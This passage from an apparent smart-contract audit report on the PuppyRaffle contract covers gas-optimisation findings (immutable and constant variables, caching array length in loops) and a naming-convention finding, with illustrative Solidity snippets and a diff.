**Recommended Mitigation:**  
- Increase test coverage to 90%+, prioritizing branch coverage.
- Add tests for edge cases, revert scenarios, and event emissions.
- Include tests for deployment scripts (DeployPuppyRaffle.sol) to improve overall coverage.

---

## Gas 

### [G-1] Unoptimized State Variables, unchanged state variable should be declared constant or immutable.

**Description:** 

- The contract defines several state variables (raffleDuration, commonImageUri, rareImageUri
and legendaryImageUri) that could be marked as immutable or constant to reduce gas
costs.
- raffleDuration is set once during deployment and never changes. This should be marked as
immutable to avoid repeated storage reads.
- Variables like commonImageUri, rareImageUri and legendaryImageUri are fixed values
that should be marked as constant.
Failing to do this increases deployment cost and runtime gas usage since values are loaded from
storage instead of directly from code.

**Impact:** Unnecessary storage reads increase gas costs. This does not affect contract security but leads to
inefficient gas usage, especially when these variables are accessed frequently.

**Proof of Concept:** 

- Each access to raffleDuration costs an SLOAD (~2100 gas). 
- Marking it as immutable reduces this to a direct value load (~3 gas). 
- Similarly, commonImageUri,rareImageUri and legendaryImageUri as constant variables are embedded in bytecode and incur no storage cost.

**Recommended Mitigation:** 

- Use the immutable keyword for values assigned only once in the constructor (raffleDuration).
- Use the constant keyword for truly constant values (commonImageUri, rareImageUri and
legendaryImageUri).

```javascript
uint256 public immutable raffleDuration;                   // Line : 24

string private constant COMMONIMAGEURI = "ipfs://***";     // Line : 38
string private constant RAREIMAGEURI = "ipfs://***";       // Line : 43
string private constant LEGENDARYIMAGEURI = "ipfs:/***";   // Line : 48
```
---

### [G-2] Storage Variables in Loops Should Be Cached

**Description:** Accessing players.length repeatedly in nested loops reads from storage each time, which is
expensive in gas. Caching the length in memory improves gas efficiency without changing logic.

**Impact:** 
- Reduces gas cost for loops, especially for large players arrays. 
- Helps prevent transactions from exceeding block gas limits, reducing DoS risk due to high gas usage.

**Recommended Mitigation:** Should be fix all the loop this way ->

```diff
+ uint256 playersLength = players.length;
- for (uint256 i = 0; i < players.length - 1; i++) {             // Line : 86
+ for (uint256 i = 0; i < playersLength - 1; i++) {
-           for (uint256 j = i + 1; j < players.length; j++) {   // Line : 87
+           for (uint256 j = i + 1; j < playersLength; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
```
---

### [CI-1] Inconsistent Naming Conventions Reduce Code Readability

**Description:** The contract employs inconsistent naming conventions for state variables and events, deviating from established Solidity best practices. For instance, state variables like entranceFee, raffleStartTime, and totalFees use camelCase without prefixes, while events like RaffleEnter use PascalCase. Additionally, there is no use of prefix-style naming (e.g., Hungarian notation) to indicate variable types or roles, such as s_ for state variables or i_ for immutable variables. Consistent naming conventions enhance code readability, improve maintainability, and reduce the cognitive load for developers and auditors, aligning with standards like those in the Solidity Style Guide (https://docs.soliditylang.org/en/latest/style-guide.html).

**Impact:** Informational. While not a security or functional issue, inconsistent naming conventions can obscure the purpose of variables and events, increasing the risk of misinterpretation during development, code reviews, or audits. This can lead to slower onboarding for new developers, maintenance challenges, and a higher likelihood of introducing bugs due to confusion over variable roles or types.

**Proof of Concept:** 

The contract exhibits mixed naming styles without clear conventions or type prefixes:  
```javascript
uint256 public immutable entranceFee;   // camelCase, no prefix
uint256 public raffleDuration;         // camelCase, no prefix
uint256 public raffleStartTime;        // camelCase, no prefix
address public previousWinner;         // camelCase, no prefix
address public feeAddress;             // camelCase, no prefix
uint64 public totalFees = 0;           // camelCase, no prefix
event RaffleEnter(address[] players);  // PascalCase, no prefix
```
In contrast, adhering to a standard like camelCase for state variables with prefixes (e.g., s_ for mutable state, i_ for immutable) and PascalCase for events with clear naming would improve clarity.

**Recommended Mitigation:**

Adopt a consistent naming convention aligned with Solidity best practices:  
- Use camelCase for state variables and functions, with prefixes like s_ for mutable state variables and i_ for immutable variables.  
- Use PascalCase for events, ensuring descriptive names that reflect their purpose.  
- Avoid ambiguous or overly generic names to enhance clarity.

Example Refactored Code:
```javascript
uint256 public immutable i_entranceFee;      // Immutable, prefixed
uint256 public immutable s_raffleDuration;   // Mutable, prefixed
uint256 public s_raffleStartTime;            // Mutable, prefixed
address public s_previousWinner;             // Mutable, prefixed
address public s_feeAddress;                 // Mutable, prefixed
uint64 public s_totalFees = 0;               // Mutable, prefixed
event RaffleEntered(address[] players);      // PascalCase, descriptive
```
Document the chosen naming convention in the project’s README or a style guide to ensure consistency across the codebase. This aligns with the Solidity Style Guide and improves maintainability for future development and audits.

---